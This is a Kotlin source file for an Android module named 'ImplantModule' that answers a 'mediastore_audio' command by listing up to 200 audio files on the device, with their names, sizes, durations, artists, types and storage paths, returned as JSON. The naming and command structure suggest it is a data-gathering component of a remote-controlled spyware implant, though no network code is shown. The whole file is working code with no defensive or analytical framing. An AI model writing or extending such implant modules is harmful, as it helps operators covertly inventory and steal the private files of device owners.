package com.platform.agent.modules

import android.content.Context
import android.os.Build
import android.provider.MediaStore
import org.json.JSONArray
import org.json.JSONObject

object MediaStoreAudioModule : ImplantModule {
    override val commandName = "mediastore_audio"

    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            val limit = params.optInt("limit", 40).coerceIn(1, 200)
            val arr = JSONArray()
            val collection = if (Build.VERSION.SDK_INT >= 29) {
                MediaStore.Audio.Media.getContentUri(MediaStore.VOLUME_EXTERNAL)
            } else {
                MediaStore.Audio.Media.EXTERNAL_CONTENT_URI
            }
            val projection = arrayOf(
                MediaStore.Audio.Media._ID,
                MediaStore.Audio.Media.DISPLAY_NAME,
                MediaStore.Audio.Media.SIZE,
                MediaStore.Audio.Media.DURATION,
                MediaStore.Audio.Media.ARTIST,
                MediaStore.Audio.Media.MIME_TYPE,
                MediaStore.Audio.Media.DATA
            )
            context.contentResolver.query(
                collection, projection, null, null,
                MediaStore.Audio.Media.DATE_ADDED + " DESC"
            )?.use { c ->
                var n = 0
                while (c.moveToNext() && n < limit) {
                    arr.put(
                        JSONObject()
                            .put("id", c.getLong(c.getColumnIndexOrThrow(MediaStore.Audio.Media._ID)))
                            .put("name", c.getString(c.getColumnIndexOrThrow(MediaStore.Audio.Media.DISPLAY_NAME)) ?: "")
                            .put("size", c.getLong(c.getColumnIndexOrThrow(MediaStore.Audio.Media.SIZE)))
                            .put("duration_ms", c.getLong(c.getColumnIndexOrThrow(MediaStore.Audio.Media.DURATION)))
                            .put("artist", c.getString(c.getColumnIndexOrThrow(MediaStore.Audio.Media.ARTIST)) ?: "")
                            .put("mime", c.getString(c.getColumnIndexOrThrow(MediaStore.Audio.Media.MIME_TYPE)) ?: "audio/*")
                            .put("path", run {
                                val i = c.getColumnIndex(MediaStore.Audio.Media.DATA)
                                if (i >= 0) c.getString(i) ?: "" else ""
                            })
                    )
                    n++
                }
            }
            JSONObject().put("ok", true).put("count", arr.length()).put("audio", arr)
        } catch (ex: SecurityException) {
            JSONObject().put("ok", false).put("error", "permission_denied")
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "mediastore_audio_failed")
        }
    }
}
